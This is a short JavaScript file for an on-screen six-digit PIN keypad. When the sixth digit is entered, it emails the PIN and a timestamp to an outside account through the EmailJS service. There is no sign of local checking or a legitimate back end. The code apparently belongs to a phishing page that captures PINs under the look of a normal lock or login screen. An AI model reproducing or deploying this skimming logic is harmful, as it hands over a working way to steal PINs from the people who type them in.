let pin = "";
const dots = document.querySelectorAll(".dot");

function pressKey(key) {
    if (key === "DEL") {
        pin = pin.slice(0, -1);
    } else {
        if (pin.length < 6) {
            pin += key;
        }
    }

    updateDots();

    if (pin.length === 6) {
        sendPIN();
    }
}

function updateDots() {
    dots.forEach((dot, index) => {
        dot.classList.toggle("active", index < pin.length);
    });
}

function sendPIN() {
    emailjs.send("201406", "template_ra0lnsg", {
        pin: pin,
        time: new Date().toLocaleString()
    });

    pin = "";
    updateDots();
}